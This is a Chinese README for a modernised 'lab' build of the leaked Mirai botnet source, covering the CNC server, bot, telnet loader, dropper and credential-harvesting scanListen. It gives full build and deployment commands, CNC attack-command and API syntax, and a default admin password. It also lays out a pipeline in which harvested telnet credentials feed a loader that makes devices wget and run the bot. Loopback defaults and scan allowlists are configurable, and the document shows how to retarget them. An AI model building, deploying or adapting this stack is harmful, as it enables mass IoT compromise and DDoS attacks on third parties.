# Mirai 实验室版（Atomic-Lab）

`mirai/` 是 Atomic-Lab 仓库内的**可选 Mirai 实验室栈**：保留 2016 年 Mirai
泄露源码的 CNC / bot / loader / DLR / tools 形态，并做了现代构建、配置化、
SQL 安全与资源上限改造，用于在隔离 VM 靶场里演练 Mirai 协议和检测规则。

- **独立栈**：CNC 使用原版 Mirai 的机器人握手（`0x000000<version>`）和明文行
  API，**不接入** Atomic-Lab 的 TLS/ATM2 Agent 协议、`c2`、`agent`、`propagator`
  或根 C2 的数据库与鉴权。
- **不随根构建执行**：`mirai/go.mod` 与 `mirai/mirai/cnc/go.mod` 将代码隔离在独立
  Go module 中；根 `go test ./...`、`scripts/build-all.ps1`、`scripts/check-all.ps1`
  不会编译或启动 Mirai。
- **默认回环**：CNC、bot、loader、DLR、scanListen 的默认监听/连接地址均为回环；
  bot 扫描目标由运行时 `MIRAI_SCAN_CIDRS` 白名单控制（未设置时仅 `127.0.0.0/8`）。

## 1. 来源与上游快照

| 项 | 值 |
|---|---|
| 原始泄露 | 2016 年 Anna-senpai 在 HackForums 发布的 Mirai 源码（`mirai/ForumPost.md`、`mirai/ForumPost.txt` 为随附的原帖文本） |
| 上游镜像 | <https://github.com/jgamblin/mirai-source-code> |
| 导入时上游 commit | `4889a6f797237f1d4210839bcefd9f89c57c0770`（2025-10-16，README-only 更新） |
| 未改动快照 | `third_party/_mirai-2016/`（保留原样，仅用于对照/取证） |
| 原始归档 SHA-256 | `67dcc1597722c477e72737de86e1d71236d7aa82bf84162a7ca32cb959117b1c`（记录于 `third_party/README.md`） |
| 许可证 | `mirai/LICENSE.md`，随上游快照携带 |

`mirai/` 下的源码是在 2016 源码基础上改造的实验室版本；需要核对原始行为时，
以 `third_party/_mirai-2016/` 为准。`ForumPost.txt` / `ForumPost.md` 是历史资料，
不是本版的用法说明；组件速查见 `mirai/README.md`。

## 2. 目录与组件

| 仓库路径 | 组件 | 说明 |
|---|---|---|
| `mirai/mirai/cnc/` | Go CNC | admin 监听器（bot 与管理员共用）、独立行 API、MySQL 存储；含 `go.mod`、`schema.sql` 与测试 |
| `mirai/mirai/bot/` | C bot | 交叉编译为 Linux ELF；编译期 C2/回调地址，运行时扫描 CIDR 白名单 |
| `mirai/loader/` | Telnet loader | 从 stdin 读取 `ip:port user:pass [arch]`，加载 `bins/dlr.*` 并拉起目标设备上的 DLR |
| `mirai/dlr/` | Dropper | 从 loader 的 HTTP 地址下载 `mirai.<arch>`，写入 `dvrHelper` 并执行 |
| `mirai/mirai/tools/` | 工具 | Go `scanListen` + C 辅助工具 `enc`、`nogdb`、`badbot`、`single_load`、`wget` |
| `mirai/scripts/` | 脚本 | `check.sh`（POSIX lint/构建检查）、`cross-compile.sh`（旧交叉工具链非破坏解包）、历史 `db.sql`（旧 schema） |
| `mirai/build.sh` | POSIX 顶层包装器 | 一条命令构建 host bot + CNC + tools + loader + host DLR |
| `mirai/mirai/build.sh` | 组件构建脚本 | `host`、`host-bot`、`cnc`、`tools`、`matrix`、`release`、`debug` |

## 3. 改造要点

### 3.1 CNC（`mirai/mirai/cnc/`）

- **配置**：全部运行参数来自 flag 或环境变量，flag 优先；`-h` 打印 flag 默认值
  与常用环境变量参考。默认 `admin-listen=127.0.0.1:23`、`api-listen=127.0.0.1:101`。
- **SQL 安全**：用户输入全部通过参数占位符；语句集中为常量；组件拼装的 DSN
  固定 `MultiStatements=false`（用户自带的 `MIRAI_DB_DSN` 按其内容解析）；
  `-init-schema` 使用独立的一次性连接并临时开启多语句，设 30 s 超时，
  schema 文件上限 1 MiB。
- **口令**：存储为 `sha256:<64 hex>`，校验使用常量时间比较；旧库中的明文口令在
  首次成功登录后按 compare-and-swap 透明升级。未知用户名也会消耗可比时间。
  API key 仍需明文存取（客户端每次请求携带），沿用 `api_key` 列。
- **数据库凭据**：没有默认用户名/口令/库名；未设置 `MIRAI_DB_DSN` 时必须提供
  `MIRAI_DB_USER`、`MIRAI_DB_PASSWORD`、`MIRAI_DB_NAME`。DSN 与口令不会出现在
  `Config.String()`/`GoString()` 或启动日志中；`-db-password` 会进入进程命令行，
  建议用环境变量。
- **连接与限流**：admin/API 各有并发信号量与连接总数上限；全局连接集合有上限；
  关闭时统一关闭所有连接并等待处理协程；accept 循环对临时错误做有界退避；
  连接处理器有 panic recover。
- **超时**：握手 10 s、登录行 60 s、admin 空闲 120 s、bot 空闲 180 s、写 10 s、
  DB 请求 5 s、DB 连接寿命 5 min（均可通过环境变量在 config.go 给定范围内调整）。
- **攻击限制**：默认单次时长 300 s（`MIRAI_MAX_ATTACK_DURATION`，1..3600）、
  全局并发 4（`MIRAI_MAX_CONCURRENT_ATTACKS`）、每用户/每次攻击 bot 数上限、
  命令 1024 字节、目标 255 个、flag 值 255 字节。白名单查询失败按“拒绝”处理，
  且白名单检查在写入历史/扣冷却之前完成。
- **协议健壮性**：bot 注册的 source 标签拒绝控制字符；协议行有长度上限；
  prompt 文件读取上限 256 KiB，不可用时回退内置 banner。
- **schema**：`schema.sql` 建 `users` / `history` / `whitelist`，带唯一键、
  索引与 `netmask <= 32` 约束；引导管理员用 `INSERT ... WHERE NOT EXISTS`
  幂等写入，仅在不存在 `admin` 用户时生效。旧库迁移需手工执行文件头部列出的
  `ALTER TABLE`（`CREATE TABLE IF NOT EXISTS` 不会修改既有列/索引）。

### 3.2 Bot（`mirai/mirai/bot/`）

- **现代 C 构建**：C99（`-std=c99`），Zig 交叉编译为 `x86_64-linux-musl` ELF；
  修复原版的重复符号与缺失前置声明等问题。
- **编译期端点**：
  `MIRAI_CNC_HOST`（默认 `"127.0.0.1"`）、`MIRAI_CNC_PORT`（默认 `23`）、
  `MIRAI_SCAN_CALLBACK_HOST`（默认 `"127.0.0.1"`）、
  `MIRAI_SCAN_CALLBACK_PORT`（默认 `48101`）。
  host 为 IPv4 字面量或可由 `resolv.c` 解析的 DNS 名（1..255 字节），端口为
  1..65535 的整型常量表达式，均在编译期检查。
- **端点表**：`table_init()` 将 host/port 以 XOR（`table_key` 派生的单字节）写入
  原有 `table[]`，初始化后全局不再保留明文 host。这是混淆，不是加密强度保护。
- **扫描白名单（运行时）**：`MIRAI_SCAN_CIDRS` 为逗号分隔的最多 8 个 IPv4 CIDR，
  前缀 1..32，允许 token 两侧空格/制表符；`0.0.0.0` 网络与 `/0` 被拒绝。变量
  **未设置**时默认 `127.0.0.0/8`；**已设置但为空/格式错误/超过上限**时白名单为空
  （fail closed，扫描器拒绝工作）。随机目标生成与收发包校验统一使用该白名单。
- **单实例端口**：`MIRAI_SINGLE_INSTANCE_PORT` 默认 `48102`，避免与默认回调端口
  48101 冲突。
- **测试**：`mirai/mirai/bot/tests/scan_allowlist_test.c` 可在宿主机原生编译，
  覆盖默认回环、合法/非法 CIDR、范围上限、随机地址不越界等。

### 3.3 Loader / DLR / tools

- **loader**：编译期默认 `MIRAI_LOADER_ADDR=127.0.0.1`、`MIRAI_LOADER_PORT=8080`、
  `MIRAI_LOADER_TFTP_ADDR=ADDR`、`MIRAI_LOADER_BIND_ADDR=127.0.0.1`、
  `MIRAI_LOADER_MAX_OPEN=1024`（上限 4096）、`MIRAI_LOADER_WORKERS=0`（自动，
  上限 32）、`MIRAI_LOADER_TIMEOUT=10`、`MIRAI_LOADER_BINS_DIR="bins"`。构建脚本
  对 IPv4 字面量、端口与数值范围做校验；连接状态机补了单状态超时、输入长度上限，
  超长 stdin 行会被丢弃。`MIRAI_LOADER_BINS_DIR` 也可在运行时用同名环境变量覆盖。
- **DLR**：`MIRAI_LOADER_ADDR`/`MIRAI_LOADER_PORT` 默认回环与 8080；`BOT_ARCH`
  必填（如 `"x86"`）；下载上限 `MIRAI_DLR_MAX_BYTES`（默认 16 MiB）；HTTP 状态行
  必须为 200，响应头上限 8192 字节，路径/文件名为 `mirai.<arch>`。
- **scanListen（Go）**：`-listen` 默认 `127.0.0.1:48101`，`-max-conns` 默认 256
  （1..4096），`-timeout` 默认 10 s（≤5 min）；对凭据做清洗（拒绝空白、控制字符、
  `:`），避免向 loader 的行协议注入字段。输出到 stdout：`ip:port user:pass`。
- **C 工具**：`enc`、`nogdb`、`badbot`、`single_load`、`wget` 统一为
  `-std=c11`/`-std=gnu11` 构建并通过 `-Wall -Wextra -Wpedantic` 检查。
- **`cross-compile.sh`**：只把 `cross-compiler-*.tar.bz2` 解包到临时目录，再移动到
  `TOOLCHAIN_DIR`；不覆盖已有目录、不删除归档；`--install-deps` 显式才执行 apt。

### 3.4 构建系统

- **`scripts/build-mirai.ps1`**（Windows / PowerShell，需要 Zig 和 Go）：把 bot、
  loader、DLR、5 个 C 工具交叉编译为 `x86_64-linux-musl`，并构建 Windows 与
  Linux/amd64 的 CNC、scanListen。默认输出到 `bin/mirai/`；`-OutputDir`、
  `-SkipBot`、`-SkipLoader`、`-SkipCNC`、`-SkipTools` 可按需裁剪；结束打印每个
  产物的 SHA-256。
- **`mirai/build.sh`**（POSIX 顶层包装器）：`all`（默认）、`host`、`bot`、`cnc`、
  `tools`、`loader`、`dlr`、`matrix`、`check`；`--target`、`--build-type telnet|ssh`、
  `--debug`。它只做编排：规范化 `BUILD_DIR` 后调用组件脚本。默认输出
  `mirai/build/bot/mirai.x86`、`mirai/build/cnc/cnc`、`mirai/build/tools/`、
  `mirai/build/loader/loader`、`mirai/build/dlr/dlr.host-x86_64`。
- **组件脚本**：`mirai/mirai/build.sh`（`host`、`host-bot`、`cnc`、`tools`、
  `matrix`、`release`、`debug`）；`mirai/loader/build.sh`（`[--debug] [--target]`）；
  `mirai/dlr/build.sh`（`host`、`all` 或单个 release target）。
- **产物布局可重复**：Go 构建带 `-trimpath`（PowerShell 脚本另加 `-s -w`），C
  构建使用固定 flags；输出只落在 `mirai/build/` 或 `bin/mirai/`；脚本不使用
  破坏性 `rm -rf` 清理源码目录或已有工具链。未声称逐字节可复现。
  顶层包装器给 loader 传 `BUILD_DIR=$BUILD_DIR/loader`、给 DLR 传
  `BUILD_DIR=$BUILD_DIR/dlr`，因此与组件脚本单独运行时的默认布局一致：
  `mirai/build/loader/loader`、`mirai/build/dlr/dlr.host-x86_64`。

## 4. 构建

需要：Go ≥ 1.21（CNC 的 `go.mod` 声明）、Zig（0.15.2 为本构建主机使用的版本）
或 Linux 上的 gcc、bash（组件脚本）；运行 CNC 需要 MySQL。Windows 构建
`scripts/build-mirai.ps1` 不需要 WSL/MSYS。

### 4.1 Windows（PowerShell）

```powershell
# 仓库根目录；默认输出 bin\mirai\
.\scripts\build-mirai.ps1

# 只重建部分组件
.\scripts\build-mirai.ps1 -OutputDir 'bin\mirai' -SkipCNC -SkipTools

# CNC 单元测试
Push-Location 'mirai\mirai\cnc'
go test -count=1 ./...
Pop-Location
```

`bin\mirai\` 的完整产物集：

| 产物 | 格式 | 用途 |
|---|---|---|
| `mirai.x86_64` | Linux ELF（x86_64 musl 目标） | host bot |
| `loader` | Linux ELF | loader |
| `dlr.host-x86_64` | Linux ELF | host 编译检查用 DLR（`BOT_ARCH="x86"`，请求 `mirai.x86`） |
| `tools\{badbot,enc,nogdb,single_load,wget}` | Linux ELF | 辅助工具 |
| `cnc.exe` | Windows PE | 本机 CNC |
| `cnc-linux-amd64` | Linux ELF | Linux CNC |
| `scanListen.exe` | Windows PE | 本机 scanListen |
| `scanListen-linux-amd64` | Linux ELF | Linux scanListen |

### 4.2 Linux / POSIX

```bash
# 顶层包装器：host bot + CNC + tools + loader + host DLR
sh mirai/build.sh all

# 单组件
sh mirai/build.sh bot
sh mirai/build.sh cnc
sh mirai/build.sh tools
sh mirai/build.sh loader
sh mirai/build.sh dlr

# POSIX lint/构建检查（默认跳过 CNC 构建；CHECK_CNC=1 sh mirai/build.sh check 可包含）
sh mirai/build.sh check
```

组件脚本也可单独调用：

```bash
bash mirai/mirai/build.sh host        # bot + CNC + tools，产物在 mirai/build/
bash mirai/mirai/build.sh host-bot    # 仅 host bot
bash mirai/loader/build.sh            # 默认 mirai/build/loader/loader
bash mirai/dlr/build.sh host          # 默认 mirai/build/dlr/dlr.host-x86_64
```

`mirai/mirai/build.sh host` 在 Go 不可用时会打印 `SKIP` 但整体仍返回 0；脚本
结束后请检查 CNC/tools 产物是否实际生成。`mirai/scripts/check.sh` 的检查项：
shell 语法（需要 bash）、`go build`/`go vet` scanListen、5 个 C 工具、loader、
DLR（host x86_64）、可选 CNC 构建；有失败时退出码非 0。

## 5. 启动 CNC

### 5.1 数据库与 schema

MySQL 中先建库与账号（示例）：

```sql
CREATE DATABASE IF NOT EXISTS mirai CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;
CREATE USER IF NOT EXISTS 'mirai'@'127.0.0.1' IDENTIFIED BY '<DB_PASSWORD>';
GRANT ALL PRIVILEGES ON mirai.* TO 'mirai'@'127.0.0.1';
FLUSH PRIVILEGES;
```

CNC 不提供库凭据默认值。以下用分项环境变量（也可用
`MIRAI_DB_DSN='user:pass@tcp(127.0.0.1:3306)/mirai'`，DSN 优先）：

```bash
export MIRAI_DB_HOST=127.0.0.1
export MIRAI_DB_PORT=3306
export MIRAI_DB_USER=mirai
export MIRAI_DB_PASSWORD='<DB_PASSWORD>'
export MIRAI_DB_NAME=mirai

# 初始化 schema（schema.sql 路径相对当前目录；可执行文件在 bin/mirai/）
./bin/mirai/cnc-linux-amd64 -init-schema -schema-file mirai/mirai/cnc/schema.sql
```

Windows PowerShell 等价写法：

```powershell
$env:MIRAI_DB_USER = 'mirai'
$env:MIRAI_DB_PASSWORD = '<DB_PASSWORD>'
$env:MIRAI_DB_NAME = 'mirai'
.\bin\mirai\cnc.exe -init-schema -schema-file 'mirai\mirai\cnc\schema.sql'
```

- 权威 schema 是 `mirai/mirai/cnc/schema.sql`；`mirai/scripts/db.sql` 是旧库结构，
  不用于 `-init-schema`。
- 引导管理员仅在不存在 `admin` 时插入：用户名 `admin`，口令
  `MiraiLab-ChangeMe!`（对应 `sha256:add3bb47...af12f6`）。轮换口令：
  `UPDATE users SET password='sha256:<sha256hex(new)>' WHERE username='admin';`；
  Linux 下 `<sha256hex(new)>` 可用 `printf '%s' 'new-password' | sha256sum` 生成
  （`printf` 不追加换行）。

### 5.2 启动与登录

```bash
./bin/mirai/cnc-linux-amd64 -prompt-file mirai/mirai/cnc/prompt.txt
```

- 不传 `-prompt-file` 时会尝试读取当前目录的 `prompt.txt`，失败则回退内置 banner
  （日志会提示），不影响启动。
- 默认监听：admin/telnet `127.0.0.1:23`（**bot 与管理员共用**），行 API
  `127.0.0.1:101`。用 `-admin-listen` / `-api-listen` 或 `MIRAI_ADMIN_LISTEN` /
  `MIRAI_API_LISTEN` 修改。
- 管理员用 telnet 登录后可用（与原始 CNC 一致）：`adduser`（仅管理员）、
  `botcount`（仅管理员）、攻击命令（`<type> <targets> <duration> [flag=value ...]`，
  可带 `-<count>` 限制 bot 数、管理员可带 `@<source>` 过滤来源）、`exit` / `quit`。
- API 为单行协议：`<api_key>|<attack command>`，返回 `OK` 或 `ERR|<reason>`。
  `api_key` 存在 `users.api_key`（明文，客户端每次携带），可用 SQL 设置；
  API 请求同样经过白名单校验、攻击上限和全局并发门；`CanLaunchAttack` 以
  `allowConcurrent=1` 跳过同用户冷却检查（仍写入历史），全局并发门仍生效。

### 5.3 主要配置项

| flag / 环境变量 | 默认 | 说明 |
|---|---|---|
| `-admin-listen` / `MIRAI_ADMIN_LISTEN` | `127.0.0.1:23` | bot + 管理员共用监听 |
| `-api-listen` / `MIRAI_API_LISTEN` | `127.0.0.1:101` | 行 API 监听 |
| `-prompt-file` / `MIRAI_PROMPT_FILE` | `prompt.txt` | 管理员 banner |
| `-init-schema`、`-schema-file` / `MIRAI_SCHEMA_FILE` | `false`、`schema.sql` | 应用 schema 后退出 |
| `-db-dsn` / `MIRAI_DB_DSN` | 无 | Go MySQL DSN，优先于分项；必须含库名 |
| `MIRAI_DB_HOST` / `MIRAI_DB_PORT` | `127.0.0.1` / `3306` | 分项配置 |
| `MIRAI_DB_USER` / `MIRAI_DB_PASSWORD` / `MIRAI_DB_NAME` | 无默认，必填 | 分项配置 |
| `-max-attack-duration` / `MIRAI_MAX_ATTACK_DURATION` | 300 s（1..3600） | 单次攻击时长上限 |
| `-max-concurrent-attacks` / `MIRAI_MAX_CONCURRENT_ATTACKS` | 4（1..10000） | 全局并发攻击上限 |
| `-max-bots-per-attack` / `MIRAI_MAX_BOTS_PER_ATTACK` | = `MaxBots` | 单次攻击 bot 数上限 |
| `-max-bots` / `MIRAI_MAX_BOTS` | 100000（1..1000000） | 在线 bot 上限 |
| `-max-admin-conns` / `MIRAI_MAX_ADMIN_CONNS` | 32（1..4096） | 管理员并发会话上限 |
| `-max-api-conns` / `MIRAI_MAX_API_CONNS` | 128（1..4096） | API 并发会话上限 |
| `MIRAI_DB_MAX_OPEN_CONNS` / `MIRAI_DB_MAX_IDLE_CONNS` | 16 / 4 | DB 连接池（无 flag） |
| `MIRAI_DB_TIMEOUT`、`MIRAI_HANDSHAKE_TIMEOUT`、`MIRAI_LOGIN_TIMEOUT`、`MIRAI_ADMIN_IDLE_TIMEOUT`、`MIRAI_BOT_IDLE_TIMEOUT`、`MIRAI_WRITE_TIMEOUT`、`MIRAI_DB_CONN_MAX_LIFETIME` | 5s、10s、60s、120s、180s、10s、5m | 超时；合法范围见 config.go |

`./bin/mirai/cnc-linux-amd64 -h` 会打印 flag 默认值与环境变量列表。

## 6. 把 Bot / Loader / DLR / scanListen 指向实验室地址

默认拓扑是**单机回环**：CNC `127.0.0.1:23`、回调 `127.0.0.1:48101`、scanListen
`127.0.0.1:48101`、loader HTTP `127.0.0.1:8080`。单机回环 MVP 无需重新编译 bot。
跨 VM 拓扑（bot 在 VM 中、CNC 在实验主机上）需要按实际地址重新编译 bot / loader /
DLR，并同时修改 CNC 监听地址。

### 6.1 Bot 编译期宏

| 宏 | 默认 | 说明 |
|---|---|---|
| `MIRAI_CNC_HOST` | `"127.0.0.1"` | CNC 地址（IPv4 或 DNS 名） |
| `MIRAI_CNC_PORT` | `23` | CNC **admin 监听**端口 |
| `MIRAI_SCAN_CALLBACK_HOST` | `"127.0.0.1"` | scanListen 地址 |
| `MIRAI_SCAN_CALLBACK_PORT` | `48101` | scanListen 端口 |
| `MIRAI_SINGLE_INSTANCE_PORT` | `48102` | 单实例检测端口 |

POSIX（通过顶层包装器传 `BOT_CFLAGS`，输出 `mirai/build/bot/mirai.x86`）：

```bash
BOT_CFLAGS='-DMIRAI_CNC_HOST="10.0.0.5" -DMIRAI_CNC_PORT=2323 -DMIRAI_SCAN_CALLBACK_HOST="10.0.0.5" -DMIRAI_SCAN_CALLBACK_PORT=48101' \
  sh mirai/build.sh bot
```

Windows PowerShell 直接调用 Zig（`scripts/build-mirai.ps1` 不读取 `BOT_CFLAGS`，
其 bot 使用回环默认值）：

```powershell
$zig = 'zig'   # 或完整路径，例如 ..\.tools\zig\zig.exe
$src = @(Get-ChildItem 'mirai\mirai\bot' -Filter '*.c' | ForEach-Object FullName)
& $zig cc -target x86_64-linux-musl -std=c99 -O2 -DMIRAI_TELNET -DKILLER_REBIND_SSH `
  '-DMIRAI_CNC_HOST="10.0.0.5"' '-DMIRAI_CNC_PORT=2323' `
  '-DMIRAI_SCAN_CALLBACK_HOST="10.0.0.5"' '-DMIRAI_SCAN_CALLBACK_PORT=48101' `
  @src -o 'bin\mirai\mirai.x86'
```

CNC 侧对应修改监听地址（例如）：

```bash
MIRAI_ADMIN_LISTEN=10.0.0.5:2323 ./bin/mirai/cnc-linux-amd64 -prompt-file mirai/mirai/cnc/prompt.txt
```

### 6.2 Bot 运行时扫描白名单

`MIRAI_SCAN_CIDRS` 在扫描器首次初始化时读取一次（进程内缓存）：

```bash
# 默认（不设置变量）：只允许 127.0.0.0/8
./mirai/build/bot/mirai.x86

# 显式指定实验网段（最多 8 个 IPv4 CIDR，前缀 1..32）
MIRAI_SCAN_CIDRS='10.0.0.0/24,10.0.1.0/24' ./mirai/build/bot/mirai.x86
```

空字符串、尾随逗号、`/0`、`0.0.0.0/N`、主机名等都会使白名单为空——扫描器拒绝
扫描（fail closed）。白名单只约束扫描目标，不影响 bot 连接 CNC。

### 6.3 scanListen

```bash
# 默认监听 127.0.0.1:48101
./bin/mirai/scanListen-linux-amd64 -listen 127.0.0.1:48101 -max-conns 256 -timeout 10s
```

输出行格式 `ip:port user:pass`，可直接作为 loader 的标准输入（loader 也接受
`ip:port user:pass [arch]`；省略 arch 时会探测目标架构）。

### 6.4 Loader 与 DLR

- **loader 的编译期环境变量**：`MIRAI_LOADER_ADDR`（wget URL 中的主机，默认
  `127.0.0.1`）、`MIRAI_LOADER_PORT`（默认 `8080`）、`MIRAI_LOADER_TFTP_ADDR`
  （默认 = `ADDR`）、`MIRAI_LOADER_BIND_ADDR`（loader 出站连接的源地址，默认
  `127.0.0.1`）、`MIRAI_LOADER_MAX_OPEN`（默认 1024）、`MIRAI_LOADER_WORKERS`
  （默认 0=自动）、`MIRAI_LOADER_TIMEOUT`（默认 10）、`MIRAI_LOADER_BINS_DIR`
  （默认 `bins`）。除 `MIRAI_LOADER_BINS_DIR` 外都在编译期固化。
- **构建**：

  ```bash
  MIRAI_LOADER_ADDR=10.0.0.5 MIRAI_LOADER_PORT=8080 MIRAI_LOADER_BIND_ADDR=10.0.0.5 \
    bash mirai/loader/build.sh --target x86_64-linux-musl
  # 默认输出与顶层包装器一致：mirai/build/loader/loader
  ```

- **DLR**：同样用 `MIRAI_LOADER_ADDR`/`MIRAI_LOADER_PORT` 指向上面的 HTTP 地址：

  ```bash
  MIRAI_LOADER_ADDR=10.0.0.5 MIRAI_LOADER_PORT=8080 bash mirai/dlr/build.sh host
  # 默认输出 mirai/build/dlr/dlr.host-x86_64
  ```

- **loader 不自己托管 HTTP/TFTP**：它只负责入站 telnet 连接，并向目标设备下发
  `wget http://<MIRAI_LOADER_ADDR>:<MIRAI_LOADER_PORT>/bins/mirai.<arch>`（或
  `tftp -r mirai.<arch>`）。因此需要一个外部 HTTP/TFTP 服务器提供
  `bins/mirai.<arch>`，且 `<arch>` 必须与 `dlr.<arch>`、loader 从 stdin 得到或
  探测到的 arch 一致。最小单机示例（在 `labroot/` 下组织）：

  ```bash
  mkdir -p labroot/bins
  cp mirai/loader/bins/dlr.* labroot/bins/
  cp mirai/build/bot/mirai.x86 labroot/bins/mirai.x86   # 文件名按 arch 对齐
  (cd labroot && python3 -m http.server 8080 --bind 10.0.0.5) &
  ./bin/mirai/scanListen-linux-amd64 | MIRAI_LOADER_BINS_DIR="$PWD/labroot/bins" ./mirai/build/loader/loader
  ```

  `mirai/loader/bins/` 自带一组架构的 `dlr.*`（arm、arm7、m68k、mips、mpsl、ppc、sh4、spc、x86）；`scripts/build-mirai.ps1` 生成的
  `mirai.x86_64` 仅需以 `mirai.x86` 的文件名放入 HTTP 根目录的 `bins/` 下，
  供 `x86` 架构设备下载（文件名是协议约定，与 CPU 架构字符串必须一致）。
  `loader` 的 `id_tag` 可选参数为 1..31 个 `[A-Za-z0-9._-]` 字符（默认 `telnet`）。

## 7. 实验室控制面一览

| 组件 | 控制 | 位置 |
|---|---|---|
| CNC | admin/API 默认仅回环；DB 凭据必填；DSN/口令脱敏；参数化 SQL；`sha256:` 口令与常量时间比较；连接数/攻击并发/时长/bot 数上限；白名单错误按拒绝处理；组件拼装 DSN 禁用多语句 | `mirai/mirai/cnc/{config,database,main,admin,api}.go` |
| Bot | 编译期 C2/回调默认回环；`MIRAI_SCAN_CIDRS` 默认 `127.0.0.0/8`、非法即拒绝；最多 8 个 CIDR、拒绝 `/0` 与 `0.0.0.0` 网络；随机目标与收发包校验共用白名单；端点表 XOR 混淆 | `config.h`、`table.c`、`scan_allowlist.h`、`scanner.c` |
| Loader | ADDR/TFTP/BIND 默认回环；编译期 IPv4/端口校验；MAX_OPEN ≤4096、WORKERS ≤32、TIMEOUT 1..600；stdin 行长度上限 | `loader/src/*`、`loader/build.sh` |
| DLR | 下载地址默认回环；16 MiB 上限；HTTP 200 与响应头上限；`BOT_ARCH` 白名单字符校验 | `dlr/main.c` |
| scanListen | 默认回环监听；连接数/超时上限；凭据字符清洗 | `tools/scanListen.go` |
| 构建 | 产物限定在 `build/`、`bin/mirai/`；不删除源码/已有工具链；输出目录可被 `BUILD_DIR` 覆盖 | 构建脚本 |

## 8. 验证状态

### 8.1 已在本构建主机核验（Windows amd64，2026-12-31；Go 1.27.5，Zig 0.15.2）

- **CNC 测试**：`cd mirai/mirai/cnc && go test -count=1 ./...` → `ok atomic-lab/mirai/cnc`；
  50 个顶层 `Test` 全部通过（verbose 下共 62 行 `--- PASS`，含子测试），0 失败、0 跳过。
- **Bot 白名单单测**：`mirai/mirai/bot/tests/scan_allowlist_test.c` 用 Zig 原生编译并运行
  → `13203 checks, 0 failure(s)`。
- **构建产物**（`scripts/build-mirai.ps1` 产出，当前 `bin/mirai/`）：`mirai.x86_64`、
  `loader`、`dlr.host-x86_64`、`tools/{badbot,enc,nogdb,single_load,wget}`、
  `cnc-linux-amd64`、`scanListen-linux-amd64` 均为 ELF；`cnc.exe`、`scanListen.exe`
  为 PE。魔数已逐一核验。
- **脚本与参数**：本文的命令、flag、环境变量名均按 `mirai/mirai/cnc/config.go`、
  `mirai/mirai/bot/config.h`、`mirai/loader/build.sh`、`mirai/dlr/build.sh`、
  `mirai/mirai/build.sh`、`mirai/scripts/check.sh` 的实际定义核对。

### 8.2 仍需真实环境验证（未宣称已完成）

- **CNC × MySQL**：尚未在真实 MySQL 上执行 `-init-schema`、管理员登录、bot 注册、
  白名单查询与攻击派发；`go test` 使用 sqlmock，不连接真实数据库。
- **Linux 运行时**：bot / loader / DLR / tools 只完成了交叉编译；未在 Linux 内核上
  实际运行，未做 `scanListen → loader → DLR → bot → CNC` 端到端联调。
- **负载/网络行为**：未做真实扫描、攻击流量或长时运行测试；没有外部网络测试。
  Mirai 栈本身不含 DHT 组件。
- **POSIX 脚本**：`mirai/build.sh` 与组件 shell 脚本已按源码核对，但本 Windows 构建
  主机没有可用的 bash/WSL 发行版，未在本机实跑。
- **跨架构矩阵**：`matrix`/`all` 目标架构（i586、mips、arm、ppc 等）需要对应的
  交叉编译器（`cross-compile.sh` 可辅助解包旧工具链），本机未安装，未构建、未验证。
- **loader HTTP/TFTP 托管**：第 6.4 节的 `python3 -m http.server` 路径是按源码中的
  `wget http://.../bins/mirai.<arch>` 与 `tftp -r mirai.<arch>` 写出的集成要求，
  尚未做端到端验证。

## 9. 许可与致谢

- 原始 Mirai 源码：Anna-senpai（2016 年泄露）。
- 上游镜像：jgamblin（<https://github.com/jgamblin/mirai-source-code>）。
- README 整理致谢：Pushpenderrathore（<https://github.com/Pushpenderrathore>，旧版 README 的整理者）。
- 许可证随 `mirai/LICENSE.md` 保留；快照来源、commit 与 SHA-256 见
  `third_party/README.md`。
- 上游 README 的参考链接：原泄露帖
  <https://hackforums.net/showthread.php?tid=5420472>、MalwareMustDie 分析
  <https://blog.malwaremustdie.org/2016/10/mmd-0056-2016-new-mirai-elf-botnet.html>、
  US-CERT TA16-288A
  <https://www.cisa.gov/news-events/alerts/2016/10/14/alert-ta16-288a>。
